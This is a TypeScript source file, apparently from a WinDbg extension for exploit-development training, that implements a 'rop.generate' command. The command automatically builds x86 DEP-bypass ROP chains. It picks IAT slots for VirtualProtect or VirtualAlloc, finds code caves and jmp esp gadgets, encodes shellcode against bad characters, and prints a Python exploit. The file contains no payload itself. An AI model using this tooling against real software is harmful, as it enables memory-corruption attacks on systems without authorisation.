import { isPlainObject } from "./invocation";
import type { CommandResult } from "../core/registry";
import { toDxResult, type DxResult } from "../core/dx_result";
import { getPointerSize } from "../core/memory";
import * as out from "../core/output";
import { buildExploitFrame } from "../rop/exploit_frame";
import { formatExploitPython } from "../rop/generate_python";
import { firstKnownAddress, hex32, normalizeExploitStrategy, planSlotDispatch, rankApiCandidates, type CapabilityIndex, type FrameWord, type SlotDispatchPlan } from "../rop";
import type { ProofPlanInput } from "../rop/proof";

export interface RopGenerateDependencies {
  help(name: string): DxResult;
  getCorpus(): CapabilityIndex | undefined;
  noCorpusMessage: string;
  staleCorpusGuard(title: string, command: string): DxResult | undefined;
  findIat(apiName: string): unknown;
  parseBadcharsOption(value: unknown): number[];
  executeCommand(name: string, options: Record<string, unknown>): CommandResult;
  buildStableAddressPredicate(): (address: bigint) => boolean;
  getEipOffset(): number | undefined;
  renderRows(title: string, rows: Array<Record<string, string>>): void;
  setResult(result: CommandResult): void;
  saveProofInput(input: ProofPlanInput): void;
  emitNextSteps(command: string, success: boolean): void;
}

/** Bind to live corpus and triage state; read both at invocation time. */
export function createRopGenerateCommand(dependencies: RopGenerateDependencies): (...args: unknown[]) => DxResult {
  const API_IAT_NAMES: Record<string, string> = {
    VirtualProtect: "VirtualProtect",
    VirtualAlloc: "VirtualAlloc",
    WriteProcessMemory: "WriteProcessMemory",
    VirtualProtectEx: "VirtualProtectEx",
    VirtualAllocEx: "VirtualAllocEx",
    WinExec: "WinExec",
  };

  return (...args: unknown[]): DxResult => {
    if (args.length === 1 && args[0] === "help") {
      return dependencies.help("rop.generate");
    }

    if (getPointerSize() !== 4) {
      const message = "rop.generate supports x86 targets only; its call frame and addresses are DWORD based.";
      const rows = [{ Error: message }];
      dependencies.renderRows("Exploit Builder", rows);
      dependencies.setResult({ command: "rop.generate", args: {}, success: false, findings: [], warnings: [], errors: [message] });
      return toDxResult("Exploit Builder", rows);
    }

    const currentRopCorpus = dependencies.getCorpus();
    if (!currentRopCorpus) {
      const rows = [{ Error: dependencies.noCorpusMessage }];
      dependencies.renderRows("Exploit Builder", rows);
      return toDxResult("Exploit Builder", rows);
    }
    const exploitStale = dependencies.staleCorpusGuard("Exploit Builder", "rop.generate");
    if (exploitStale) return exploitStale;

    const options = isPlainObject(args[0])
      ? args[0]
      : { api: args[0], shellcode: args[1], badchars: args[2], module: args[3], offset: args[4] };

    const DEP_BYPASS_APIS = ["VirtualProtect", "VirtualAlloc", "WriteProcessMemory", "VirtualProtectEx", "VirtualAllocEx"];

    // Badchar check on a DWORD
    const isDwordBadcharFree = (value: number, bad: number[]): boolean => {
      if (bad.length === 0) return true;
      const badSet = new Set(bad.map(b => b & 0xff));
      const v = value >>> 0;
      for (let i = 0; i < 4; i++) if (badSet.has((v >>> (i * 8)) & 0xff)) return false;
      return true;
    };

    const badchars = dependencies.parseBadcharsOption(options.badchars);
    const preferredModule = typeof options.module === "string" ? options.module.trim().toLowerCase() : undefined;
    // Built once: an IAT slot rides in the payload as a `pop`-operand data word,
    // so it must sit at an address that does not relocate under ASLR, or the
    // deref reads garbage on the next launch.
    const isStableAddr = dependencies.buildStableAddressPredicate();

    // IAT slot discovery helper — returns the best usable slot, or undefined.
    // sc.iat_find returns a DxResult directly (not through setResult/lastResult),
    // so we read each row's Slot/Owner from the returned DxResult's rows.
    //
    // The table can list the same API in many modules. Row 0 is not special, and
    // on a target where most DLLs relocate it is often an unstable slot. Rank the
    // rows: a slot must be at a stable (non-relocating) address and badchar-free
    // to be usable at all, and a slot owned by the module the user is building
    // against is preferred. Fall back to row 0 only when nothing scores, so the
    // caller still gets the old behaviour (plus a warning) rather than nothing.
    const discoverIatSlot = (apiName: string): { slot?: number; stable: boolean; clean: boolean; owner?: string } | undefined => {
      const iatName = API_IAT_NAMES[apiName];
      if (!iatName) return undefined;
      try {
        const dxResult = dependencies.findIat(iatName) as { rows?: { length: number; [i: number]: Record<string, string> } } | undefined;
        if (!dxResult?.rows || dxResult.rows.length === 0) return undefined;

        type SlotRow = { slot: number; stable: boolean; clean: boolean; owner?: string; index: number };
        const parsed: SlotRow[] = [];
        for (let i = 0; i < dxResult.rows.length; i++) {
          const row = dxResult.rows[i] as Record<string, string>;
          const match = /0x([0-9a-fA-F]+)/i.exec(String(row.Slot ?? ""));
          if (!match) continue;
          const slot = parseInt(match[1], 16) >>> 0;
          const owner = typeof row.Owner === "string" ? row.Owner : undefined;
          parsed.push({
            slot,
            stable: isStableAddr(BigInt(slot)),
            clean: isDwordBadcharFree(slot, badchars),
            owner,
            index: i,
          });
        }
        if (parsed.length === 0) return undefined;

        const ownerMatches = (owner?: string): boolean =>
          preferredModule !== undefined && owner !== undefined && owner.toLowerCase().includes(preferredModule);
        const score = (r: SlotRow): number =>
          (r.stable ? 4 : 0) + (r.clean ? 2 : 0) + (ownerMatches(r.owner) ? 1 : 0);
        parsed.sort((a, b) => score(b) - score(a) || a.index - b.index);

        const best = parsed[0];
        return { slot: best.slot, stable: best.stable, clean: best.clean, owner: best.owner };
      } catch { /* not available */ }
      return undefined;
    };
    const isAutoApi = String(options.api ?? "").toLowerCase() === "auto";

    // ── API auto-selection ───────────────────────────────────────────────
    let strategyName: string | undefined;

    if (isAutoApi) {
      out.section("API Auto-Selection");
      out.info("Evaluating DEP bypass candidates...");

      const candidates = rankApiCandidates(DEP_BYPASS_APIS, (apiName) => {
        const found = discoverIatSlot(apiName);
        return { slot: found?.slot, slotClean: found?.clean ?? false };
      });

      // Report all candidates
      for (const c of candidates) {
        const status = c.iatSlot !== undefined
          ? `${hex32(c.iatSlot)}${c.slotClean ? "" : " [BADCHAR]"}`
          : "not found";
        const marker = c === candidates[0] ? " ← SELECTED" : "";
        out.info(`  ${c.api.padEnd(20)} IAT: ${status.padEnd(24)} Score: ${String(c.score).padStart(3)}  (${c.reasons.join("; ")})${marker}`);
      }

      const best = candidates[0];
      if (best.iatSlot === undefined) {
        out.warn("No API found in IAT. The selected candidate will require a manual iatSlot override.");
      }
      strategyName = best.api;
      out.info(`Selected: ${strategyName} (score ${best.score})`);
    } else {
      strategyName = normalizeExploitStrategy(String(options.api ?? "VirtualAlloc"));
      if (
        !strategyName ||
        strategyName === "Stack Pivot" ||
        strategyName === "LoadLibraryA" ||
        strategyName === "GetProcAddress"
      ) {
        const rows = [{
          Error: "rop.generate supports VirtualProtect, VirtualAlloc, WriteProcessMemory, WinExec, Ex variants, or 'auto'. Got: " + String(options.api ?? "(none)"),
        }];
        dependencies.renderRows("Exploit Builder", rows);
        return toDxResult("Exploit Builder", rows);
      }
    }

    const shellcodeHex = String(options.shellcode ?? "");
    const entrySkew = Number(options.entrySkew ?? 0);
    const allWarnings: string[] = [];
    const allErrors: string[] = [];

    out.section(`Exploit Builder — ${strategyName}`);

    // --- Step 1: Resolve IAT slot ---
    let iatSlotAddr: number | undefined;
    if (options.iatSlot !== undefined) {
      iatSlotAddr = Number(options.iatSlot) >>> 0;
      out.info(`IAT slot: ${hex32(iatSlotAddr)} (user-supplied)`);
    } else {
      const found = discoverIatSlot(strategyName);
      iatSlotAddr = found?.slot;
      if (found?.slot !== undefined) {
        const ownerNote = found.owner ? `, owner ${found.owner}` : "";
        out.info(`IAT slot: ${hex32(found.slot)} (auto-discovered for ${strategyName}${ownerNote})`);
        if (!found.stable) {
          const warning = `Auto-discovered IAT slot ${hex32(found.slot)} is in a module that relocates under ASLR; its address will change between runs. Pass a slot in a non-relocating module via iatSlot, or run sc.iat_find("${strategyName}") to choose one.`;
          allWarnings.push(warning);
          out.warn(warning);
        }
        if (!found.clean) {
          const warning = `Auto-discovered IAT slot ${hex32(found.slot)} contains a bad character; it cannot be written as a chain operand. Pass a clean slot via iatSlot, or run sc.iat_find("${strategyName}").`;
          allWarnings.push(warning);
          out.warn(warning);
        }
      } else {
        allWarnings.push(`Could not auto-discover IAT slot for ${strategyName}. Pass iatSlot manually, or run: dx @$osed().sc.iat_find("${strategyName}")`);
        out.warn(`IAT slot not found — use iatSlot parameter or run sc.iat_find("${strategyName}")`);
      }
    }

    // --- Step 2: Resolve writable buffer address ---
    let bufAddr: string | undefined;
    if (options.buf !== undefined) {
      bufAddr = typeof options.buf === "number"
        ? `0x${(options.buf >>> 0).toString(16).padStart(8, "0")}`
        : String(options.buf).trim();
      out.info(`Buffer: ${bufAddr} (user-supplied)`);
    } else {
      let bufDiscoveryError: string | undefined;
      try {
        const cavesResult = dependencies.executeCommand("code_caves", {
          module: options.module,
          minSize: 0x200,
          maxResults: 5,
        });
        if (cavesResult.success && cavesResult.findings.length > 0) {
          const cave = cavesResult.findings.find(
            (c) => (c as Record<string, unknown>).writable === true,
          ) as Record<string, unknown> | undefined;
          if (cave) {
            const caveAddr = String(cave.address ?? "");
            const addrMatch = /0x([0-9a-fA-F]+)/i.exec(caveAddr);
            if (addrMatch) {
              bufAddr = `0x${addrMatch[1]}`;
              const caveSize = cave.size ?? "?";
              out.info(`Buffer: ${bufAddr} (code cave, ${caveSize} bytes, module: ${cave.module ?? "?"})`);
            }
          } else {
            allWarnings.push("Code caves found but none confirmed writable. Pass buf address, or verify with !vprot.");
            out.warn("Code caves found but none writable — use buf parameter or verify with !vprot");
          }
        }
      } catch (err) {
        // code_caves itself threw (e.g. module not resolvable); fall through to
        // the manual-buffer path below, but keep the reason for debugging.
        bufDiscoveryError = err instanceof Error ? err.message : String(err);
      }
      if (!bufAddr) {
        const reason = bufDiscoveryError ? ` (code_caves error: ${bufDiscoveryError})` : "";
        allWarnings.push(`Could not auto-discover writable buffer${reason}. Pass buf address, or run: dx @$osed().code_caves(module)`);
        out.warn("Writable buffer not found — use buf parameter or run code_caves()");
        bufAddr = "BUF";
      }
    }

    // --- Step 3: Find return gadget ---
    let retGadgetAddr: bigint | undefined;
    let retGadgetSeq = "";
    const jmpEspCandidates = currentRopCorpus.query({
      capability: "DISPATCH_JMP_REGISTER",
      executableOnly: true,
    });
    const jmpEsp = jmpEspCandidates.find((g) => {
      const cap = g.capabilities.find((c) => c.kind === "DISPATCH_JMP_REGISTER");
      return cap && cap.register === "esp";
    });
    if (jmpEsp) {
      retGadgetAddr = firstKnownAddress(jmpEsp);
      retGadgetSeq = jmpEsp.instructions.map((i) => i.normalizedText || i.originalText).join(" ; ");
    }

    let retAddrWord: FrameWord;
    if (options.retAddr !== undefined) {
      const ra = typeof options.retAddr === "number"
        ? `0x${(options.retAddr >>> 0).toString(16)}`
        : String(options.retAddr).trim();
      if (/^(0x)?[0-9a-fA-F]+$/.test(ra)) {
        retAddrWord = { value: parseInt(ra.replace(/^0x/i, ""), 16) >>> 0, comment: "return address (user-supplied)" };
      } else {
        retAddrWord = { placeholder: ra.toUpperCase(), comment: "return address (user-supplied placeholder)" };
      }
    } else if (retGadgetAddr !== undefined) {
      retAddrWord = { value: Number(retGadgetAddr), comment: `return via: ${retGadgetSeq}` };
      out.info(`Return gadget: ${hex32(retGadgetAddr)} — ${retGadgetSeq}`);
    } else {
      retAddrWord = { placeholder: "RETADDR", comment: "return address — find jmp esp or similar" };
      allWarnings.push("No jmp esp gadget found for post-call return. Supply retAddr or find one with: rop.query({capability: 'DISPATCH_JMP_REGISTER'})");
      out.warn("No jmp esp found — supply retAddr or query the corpus");
    }

    // --- Step 4: Find writable address for out-params ---
    let writableWord: FrameWord;
    if (options.writable !== undefined) {
      writableWord = { value: Number(options.writable) >>> 0, comment: "writable dword (out-param sink)" };
    } else {
      const bufParsed = /^0x([0-9a-fA-F]+)$/i.exec(bufAddr);
      if (bufParsed) {
        writableWord = { value: (parseInt(bufParsed[1], 16) + 0x100) >>> 0, comment: "writable dword (BUF+0x100, out-param sink)" };
      } else {
        writableWord = { placeholder: "WRITABLE", comment: "any writable dword for out-param" };
      }
    }

    // --- Step 5: Build the frame ---
    const frame = buildExploitFrame(strategyName, retAddrWord, writableWord);
    const frameSpec = frame
      .map((w) => {
        if (w.derefSlot !== undefined) return `[${hex32(w.derefSlot)}]`;
        if (w.placeholder) return w.placeholder;
        return hex32(w.value!);
      })
      .join(" ");

    // --- Step 6: Build slot_call chain ---
    let chainPlan: SlotDispatchPlan | undefined;
    if (iatSlotAddr !== undefined) {
      chainPlan = planSlotDispatch(
        currentRopCorpus,
        /^0x[0-9a-fA-F]+$/i.test(bufAddr)
          ? { value: parseInt(bufAddr.replace(/^0x/i, ""), 16) >>> 0 }
          : { placeholder: bufAddr.toUpperCase() },
        iatSlotAddr,
        frame,
        badchars,
        dependencies.buildStableAddressPredicate(),
        entrySkew,
      );

      if (chainPlan.success) {
        out.info(`Chain: ${chainPlan.steps.length} steps, ${chainPlan.stackBytes} bytes`);
        if (chainPlan.placeholders.length > 0) {
          out.info(`Placeholders to resolve: ${chainPlan.placeholders.join(", ")}`);
        }
      } else {
        for (const u of chainPlan.unsatisfied) {
          allWarnings.push(u);
          out.warn(u);
        }
      }
    }

    // --- Step 7: Encode shellcode ---
    let encodeResult: Record<string, unknown> | undefined;
    if (shellcodeHex.trim().length > 0) {
      try {
        const encResult = dependencies.executeCommand("encode", {
          shellcode: shellcodeHex,
          exclude: badchars.length > 0 ? badchars : [0, 10, 13],
        });
        if (encResult.success && encResult.findings.length > 0) {
          encodeResult = encResult.findings[0] as Record<string, unknown>;
          out.info(`Shellcode: ${(encodeResult.totalSize as number)} bytes (key: ${encodeResult.keyHex}, stub: ${encodeResult.stubSize} bytes)`);
        } else {
          for (const e of encResult.errors) allErrors.push(e);
          for (const w of encResult.warnings) allWarnings.push(w);
        }
      } catch (err) {
        allWarnings.push(`Shellcode encoding failed: ${err instanceof Error ? err.message : String(err)}`);
      }
    }

    // --- Step 8: Generate Python exploit ---
    out.section("Python Exploit");
    const pythonLines = formatExploitPython({
      strategyName,
      explicitOffset: options.offset,
      triageOffset: options.offset === undefined ? dependencies.getEipOffset() : undefined,
      chainPlan,
      bufAddr,
      iatSlotAddr,
      frameSpec,
      badchars,
      encodedShellcode: encodeResult,
      shellcodeHex,
      pointerSize: getPointerSize(),
    });
    for (const line of pythonLines) {
      out.print(line);
    }

    // --- Warnings and summary ---
    for (const w of allWarnings) out.warn(w);
    for (const e of allErrors) out.error(e);

    const rows: Array<Record<string, string>> = [
      {
        API: strategyName,
        "IAT Slot": iatSlotAddr !== undefined ? hex32(iatSlotAddr) : "not found",
        Buffer: bufAddr,
        Chain: chainPlan?.success ? `${chainPlan.steps.length} steps` : "incomplete",
        Shellcode: encodeResult ? `${encodeResult.totalSize} bytes` : "none",
        Return: retGadgetAddr !== undefined ? hex32(retGadgetAddr) : "placeholder",
      },
    ];
    dependencies.renderRows("Exploit Builder", rows);
    dependencies.setResult({
      command: "rop.generate",
      args: { ...options, resolvedApi: strategyName },
      success: (chainPlan?.success ?? false) && allErrors.length === 0,
      findings: [{ python: pythonLines, chain: chainPlan, encode: encodeResult }],
      warnings: allWarnings,
      errors: allErrors,
    });
    if (chainPlan?.success && chainPlan.steps.length > 0) {
      dependencies.saveProofInput({ chain: chainPlan.steps, corpus: currentRopCorpus, api: strategyName });
    }
    dependencies.emitNextSteps("rop.generate", chainPlan?.success ?? false);
    return toDxResult("Exploit Builder", rows);
  };
}
